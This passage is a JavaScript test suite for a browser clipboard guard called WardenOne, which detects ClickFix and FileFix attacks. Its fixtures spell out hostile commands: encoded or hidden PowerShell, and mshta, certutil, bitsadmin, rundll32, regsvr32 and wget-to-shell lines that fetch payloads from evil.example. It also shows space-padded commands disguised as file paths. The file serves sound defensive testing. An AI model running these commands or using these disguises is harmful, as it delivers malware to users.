      'a copy nobody pressed is still refused, even of the page\'s own command');
  });

  /* A page showing a wallet address whose "Copy" button writes a shell command instead. Nothing on the
     page says to paste anywhere, so only the hidden payload gives it away. */
  const BYPASS_PS = (tail) => cmd('power', 'shell -e', 'p bypass -c ', tail);
  const HIDDEN_PS = () => cmd('power', 'shell -w hid', 'den -c Start-Process notepad');
  await check('a shell command the page never shows is refused even after a press', async () => {
    for (const copied of [BYPASS_PS('echo INERT'), HIDDEN_PS()]) {
      const runtime = run({ page: 'https://copy-coupon-code.click/behav/clipboard-swap',
        body: 'Copy Wallet Address 0x1111222233334444555566667777888899990000 Copy Code', userActivated: true });
      await assert.rejects(runtime.navigator.clipboard.writeText(copied), /Blocked by WardenOne/, copied);
      assert.strictEqual(runtime.writes.length, 0, 'the hidden command reached the clipboard');
      assert(runtime.activities().some((a) => a.type === 'warned_clickfix_clipboard'), JSON.stringify(runtime.activities()));
    }
  });
  await check('a shell command printed on the page copies normally', async () => {
    const cases = [
      ['https://www.techblog.example/run-script', BYPASS_PS('.\\setup.ps1')],
      ['https://www.techblog.example/hidden', HIDDEN_PS()],
      ['https://tool.example/install', cmd('PowerShell -ExecutionPolicy Bypass -File install.ps1')],
    ];
    for (const [page, command] of cases) {
      const runtime = run({ page, body: 'Run this in an admin window:\n' + command + '\nCopy', userActivated: true });
      await runtime.navigator.clipboard.writeText(command);
      runtime.flushTimers();
      assert.strictEqual(runtime.writes.length, 1, 'blocked a printed command on ' + page);
      assert.strictEqual(runtime.activities().length, 0, 'warned on a printed command: ' + page);
    }
  });
  await check('an ordinary hidden shell command, without bypass or hidden flags, is left alone', async () => {
    const runtime = run({ page: 'https://tool.example/', body: 'Copy', userActivated: true });
    await runtime.navigator.clipboard.writeText(cmd('power', 'shell Get-Process'));
    assert.strictEqual(runtime.writes.length, 1);
    assert.strictEqual(runtime.activities().length, 0);
    const docs = run({ page: 'https://learn.microsoft.com/en-us/powershell/', body: 'Copy', userActivated: true });
    await docs.navigator.clipboard.writeText(BYPASS_PS('Get-Help'));
    assert.strictEqual(docs.writes.length, 1, 'a documentation host copy was refused');
  });

  /* FileFix: the command goes into File Explorer's address bar, padded so only the fake path at its end shows. */
  const EXPLORER_STEPS = 'To open the shared file: copy the file path below, open File Explorer and select the address bar (CTRL + L), then paste the file path and press Enter.';
  const FAKE_PATH = ' '.repeat(90) + '# C:\\company\\internal-secure\\HRPolicy.docx';
  const PLAIN_PS = () => cmd('Power', 'shell.exe -c ping example.com');
  await check('a command dressed up as a file path is refused even after a press', async () => {
    const disguised = {
      'behind a comment': PLAIN_PS() + FAKE_PATH,
      'inside conhost': cmd('con', 'host.exe ') + PLAIN_PS() + FAKE_PATH,
      'padded without a comment': PLAIN_PS() + '; $x="' + ' '.repeat(60) + 'C:\\company\\HRPolicy.docx"',
      'on a network share': cmd('cm', 'd /c ping example.com') + ' '.repeat(60) + '& rem \\\\fileserver\\hr\\policy.docx',
      'as a fake captcha note': PLAIN_PS() + ' # I am not a robot - reCAPTCHA Verification ID: 146820',
      'already caught before': ENCODED_PS() + FAKE_PATH,
    };
    for (const [name, copied] of Object.entries(disguised)) {
      for (const body of [EXPLORER_STEPS, 'Welcome to our shop.']) {
        const runtime = run({ page: 'https://files.example.test/', body, userActivated: true });
        await assert.rejects(runtime.navigator.clipboard.writeText(copied), /Blocked by WardenOne/, name);
        assert.strictEqual(runtime.writes.length, 0, name + ' reached the clipboard');
        assert.strictEqual(runtime.activities()[0].detail.blocked, true, name);
        assert(/hid a command/.test(JSON.stringify(runtime.document.documentElement.children.concat(runtime.body.children), (k, v) => k === 'parentNode' ? undefined : v)), name + ' panel names the trick');
        assert(!JSON.stringify(runtime.logs).includes('example.com'), name + ' leaked the command into Activity Center');
      }
    }
  });
  await check('mshta.exe is recognized with its extension', async () => {
    const runtime = run({ body: 'Ordinary page.' });
    await assert.rejects(runtime.navigator.clipboard.writeText(cmd('msh', 'ta.exe https://a.example/x')), /Blocked by WardenOne/);
  });
  await check('a File Explorer page that copies a command it never shows is refused', async () => {
    const hidden = run({ page: 'https://files.example.test/', body: EXPLORER_STEPS, userActivated: true });
    await assert.rejects(hidden.navigator.clipboard.writeText(PLAIN_PS()), /Blocked by WardenOne/);
    const shown = run({ page: 'https://guide.example.test/', body: EXPLORER_STEPS + '\n' + PLAIN_PS(), userActivated: true });
    await shown.navigator.clipboard.writeText(PLAIN_PS());
    assert.strictEqual(shown.writes.length, 1, 'a printed command was refused');
    assert.strictEqual(shown.activities().length, 0, 'a printed command was warned about');
  });
  await check('honest File Explorer guides stay quiet', async () => {
    const guides = [
      'Copy the path. Open File Explorer, click the address bar, press Ctrl+V and hit Enter to open your mods folder.',
      'Paste this into the File Explorer address bar to find your saves.',
      'Click the address bar in File Explorer, type cmd and press Enter to open a command prompt there.',
    ];
    for (const body of guides) {
      for (const copied of ['%appdata%\\.minecraft\\mods', 'C:\\Users\\me\\Saved Games', '\\\\fileserver\\hr\\policy.docx', 'cmd', 'npm install express']) {
        const runtime = run({ page: 'https://modding.example.test/', body, userActivated: true });
        await runtime.navigator.clipboard.writeText(copied);
        runtime.observers.forEach((fn) => { try { fn([], [], [], true); } catch (_) {} });
        runtime.flushTimers();
        assert.strictEqual(runtime.writes.length, 1, 'blocked ' + copied);
        assert.strictEqual(runtime.activities().length, 0, 'warned about ' + copied + ': ' + JSON.stringify(runtime.activities()));
        assert.strictEqual(runtime.body.children.length, 0, 'a panel opened over a guide');
      }
    }
  });
  await check('commands that only mention a path or a comment copy normally', async () => {
    for (const copied of [
      cmd('power', 'shell Get-ChildItem C:\\Users\\me\\Documents'),
      cmd('cm', 'd /k cd C:\\projects\\app'),
      'curl https://api.example.test/v1/items # lists every item',
      'robocopy C:\\a D:\\b /mir',
    ]) {
      const runtime = run({ page: 'https://tool.example.test/', body: 'Copy', userActivated: true });
      await runtime.navigator.clipboard.writeText(copied);
      assert.strictEqual(runtime.writes.length, 1, 'blocked ' + copied);
      assert.strictEqual(runtime.activities().length, 0, 'warned about ' + copied);
    }
  });
  await check('a fake human check that sends you to File Explorer is named', () => {
    const runtime = run({ page: 'https://files.example.test/', body: 'Verify you are human\nPaste the code into File Explorer and press Enter' });
    runtime.flushTimers();
    assert(runtime.activities().some((a) => a.type === 'warned_clickfix_fake_captcha'), JSON.stringify(runtime.activities()));
  });
  await check('long runs of spaces cannot stall the guard', async () => {
    const runtime = run({ body: 'Copy', userActivated: true });
    const began = Date.now();
    await runtime.navigator.clipboard.writeText('cmd ' + (' '.repeat(3000) + 'cmd ').repeat(20) + 'end');
    assert(Date.now() - began < 500, 'took ' + (Date.now() - began) + ' ms');
  });

  await check('a documentation host suppresses instruction-only noise', () => {
    const runtime = run({
      page: 'https://developer.mozilla.org/en-US/docs/Tools/Browser_Console',
      body: 'Open DevTools or press F12 to inspect this example.',
    });
    assert.strictEqual(runtime.activities().length, 0);
    assert.strictEqual(runtime.body.children.length, 0);
  });

  // -------------------------------------------------------------------------
  // The documentation list must never become a way past the guard
  // -------------------------------------------------------------------------
  await check('fake verification still fires on every documentation host', async () => {
    const pages = [
      'https://github.com/evil/repo',
      'https://raw.githubusercontent.com/evil/x/main/README.md',
      'https://learn.microsoft.com/evil',
      'https://www.npmjs.com/package/evil',
      'https://free-robux.github.io/verify',
      'https://claim-reward.gitlab.io/check',
    ];
    for (const page of pages) {
      const runtime = run({
        page,
        body: FAKE_VERIFY_FLOW(),
        userActivated: true,
      });
      await assert.rejects(
        runtime.navigator.clipboard.writeText(DOWNLOAD_RUN('evil.example')),
        /Blocked by WardenOne/,
        'fake verification was not blocked on: ' + page
      );
      runtime.flushTimers();
      const types = runtime.activities().map((entry) => entry.type);
      assert(types.includes('warned_clickfix_correlated'), 'no correlation recorded on: ' + page);
    }
  });

  await check('a public-suffix host is never treated as documentation', () => {
    const list = (SOURCE.match(/CLICKFIX_DOC_HOST=\/\(\^\|\\\.\)\(([^)]*)\)\$\/i/) || [])[1] || '';
    assert(list, 'could not read the documentation host list');
    for (const suffix of ['github\\.io', 'gitlab\\.io', 'pages\\.dev', 'netlify\\.app', 'vercel\\.app',
      'web\\.app', 'firebaseapp\\.com', 'workers\\.dev', 'readthedocs\\.io', 'glitch\\.me']) {
      assert(!list.includes(suffix),
        suffix.replace(/\\/g, '') + ' is a public suffix: trusting it hands every attacker a quiet host');
    }
  });

  // -------------------------------------------------------------------------
  // Scope and honesty
  // -------------------------------------------------------------------------
  await check('the guard does not hook Chrome DevTools or replace Console APIs', () => {
    assert(!/console\.(log|debug|info)\s*=/.test(GUARD), 'the guard reassigns a Console method');
    assert(!/chrome\.devtools/.test(GUARD), 'the guard reaches for the DevTools API');
    const outcome = /outcome:blocked\?"[^"]*":"([^"]*)"/.exec(GUARD);
    assert(outcome && /did not access or modify Chrome DevTools/.test(outcome[1]),
      'the unblocked outcome does not state that DevTools was untouched');
  });

  await check('Activity labels never claim a warning was blocked when it was not', () => {
    const runtime = run({ body: 'Press F12' + PASTE_STEP + ' to continue' });
    const activity = runtime.activities()[0];
    assert.strictEqual(activity.detail.blocked, false);
    assert(/Warning only/i.test(activity.detail.outcome), 'an unblocked event does not say it was warning-only');
    for (const type of CLICKFIX_TYPES) {
      if (type === 'warned_command_paste') continue;
      assert(HISTORY.includes(type + ':'), 'Activity Center has no label for ' + type);
    }
  });

  await check('turning the guard off removes its behavior', async () => {
    /* No gesture, so an enabled guard would refuse this one. */
    const runtime = run({ body: 'Ordinary page.', userActivated: false, enabled: false });
    await runtime.navigator.clipboard.writeText(ENCODED_PS());
    runtime.flushTimers();
    assert.strictEqual(runtime.activities().length, 0, 'a disabled guard still recorded activity');
    assert.strictEqual(runtime.writes.length, 1, 'a disabled guard still blocked the clipboard');
  });

  await check('changing Command paste guard reloads the page to install or remove hooks', () => {
    const popup = fs.readFileSync(layoutPath(ROOT, 'popup.js'), 'utf8');
    assert(/commandPasteGuard/.test(popup), 'the popup no longer exposes the guard');
  });

  // -------------------------------------------------------------------------
  // Delivery techniques, and the one that needs context
  // -------------------------------------------------------------------------
  await check('the known delivery techniques are all recognized', async () => {
    const variants = [
      ['pwsh encoded', cmd('pw', 'sh.exe -en', 'c AAAA')],
      ['abbreviated -ec', cmd('power', 'shell.exe -e', 'c AAAA')],
      ['mshta over http', cmd('msh', 'ta https://evil.example/a.hta')],
      ['certutil urlcache', cmd('cert', 'util -urlcache -split -f https://evil.example/a.exe')],
      ['bitsadmin transfer', cmd('bits', 'admin /transfer j https://evil.example/a.exe C:\\a.exe')],
      ['rundll32 over http', cmd('rund', 'll32 https://evil.example/a.dll,Entry')],
      ['regsvr32 scriptlet', cmd('regs', 'vr32 /s /n /u /i:https://evil.example/a.sct scrobj.dll')],
      ['WebClient DownloadString', cmd('power', 'shell -c "(New-Object Net.WebClient).Download',
        'String(\'https://evil.example/a\')"')],
      ['wget piped to a shell', cmd('wg', 'et -qO- https://evil.example/i.sh | s', 'h')],
    ];
    for (const [name, sample] of variants) {
      const runtime = run({ body: 'Ordinary page.', userActivated: false });
      await assert.rejects(runtime.navigator.clipboard.writeText(sample), /Blocked by WardenOne/,
        'not recognized: ' + name);
      runtime.flushTimers();
      assert.strictEqual(runtime.activities()[0].type, 'warned_clickfix_clipboard', 'not recorded: ' + name);
    }
  });

  await check('a bare cmd /c is too weak to stand on its own', async () => {
    /* Every batch file and half the docs on the internet contain one. It counts
       only alongside console or scam context, never by itself. */
    const runtime = run({ body: 'Ordinary page.', userActivated: false });
    await runtime.navigator.clipboard.writeText(cmd('cm', 'd.exe /c calc.exe'));
    runtime.flushTimers();
    assert.strictEqual(runtime.activities().length, 0, 'a bare cmd /c warned on its own');
    assert.strictEqual(runtime.writes.length, 1, 'a bare cmd /c was blocked on its own');
  });

  // -------------------------------------------------------------------------
  // Every route to the clipboard obeys the same gesture rule
  // -------------------------------------------------------------------------
  await check('clipboard.write of a ClipboardItem follows the gesture rule', async () => {
    const item = () => ({
      types: ['text/plain'],
      getType: () => Promise.resolve({ text: () => Promise.resolve(ENCODED_PS()) }),
    });
    const refused = run({ body: 'Ordinary page.', userActivated: false });
    await assert.rejects(refused.navigator.clipboard.write([item()]), /Blocked by WardenOne/);
    refused.flushTimers();
    assert.strictEqual(refused.itemWrites.length, 0, 'the item still reached the native clipboard');
    assert.strictEqual(refused.activities()[0].type, 'warned_clickfix_clipboard');

    const allowed = run({ body: 'Ordinary page.', userActivated: true });
    await allowed.navigator.clipboard.write([item()]);
    assert.strictEqual(allowed.itemWrites.length, 1, 'a copy the user asked for was blocked');
  });

  await check('execCommand copy is inspected through the current selection', () => {
    const runtime = run({ body: 'Ordinary page.', selection: ENCODED_PS(), userActivated: true });
    runtime.document.execCommand('copy');
    runtime.flushTimers();
    assert.strictEqual(runtime.activities()[0].type, 'warned_clickfix_clipboard',
      'a selection copied through execCommand was not inspected');
  });

  await check('a real copy event is inspected and a synthetic one is left alone', () => {
    const fire = (isTrusted, userActivated) => {
      const reachedNative = [];
      let prevented = false;
      const runtime = run({ body: 'Ordinary page.', userActivated });
      const event = {
        isTrusted,
        preventDefault() { prevented = true; },
        clipboardData: { setData(type, value) { reachedNative.push([type, String(value)]); } },
      };
      runtime.listeners.copy(event);
      event.clipboardData.setData('text/plain', ENCODED_PS());
      runtime.flushTimers();
      return { runtime, reachedNative, prevented };
    };

    /* A real copy with nothing behind it: refused before it reaches the clipboard. */
    const pageDriven = fire(true, false);
    assert.strictEqual(pageDriven.reachedNative.length, 0, 'the command reached the real setData');
    assert.strictEqual(pageDriven.prevented, true, 'the copy was not prevented');
    assert.strictEqual(pageDriven.runtime.activities()[0].detail.blocked, true);

    /* A real copy you asked for: allowed, and only recorded. */
    const userDriven = fire(true, true);
    assert.strictEqual(userDriven.reachedNative.length, 1, 'a copy the user asked for was blocked');
    assert.strictEqual(userDriven.runtime.activities()[0].detail.blocked, false);

    /* A synthetic event is not a copy at all -- the page dispatched it. Touching
       it would let a page manufacture warnings about itself. */
    for (const activated of [true, false]) {
      const synthetic = fire(false, activated);
      assert.strictEqual(synthetic.reachedNative.length, 1, 'a synthetic copy event was interfered with');
      assert.strictEqual(synthetic.prevented, false, 'a synthetic copy event was prevented');
      assert.strictEqual(synthetic.runtime.activities().length, 0, 'a synthetic copy event was recorded');
    }
  });

  console.log('\n' + passed + ' ClickFix guard checks passed.');
})().catch((error) => {
  console.error(error && error.message ? error.message : error);
  process.exit(1);
});
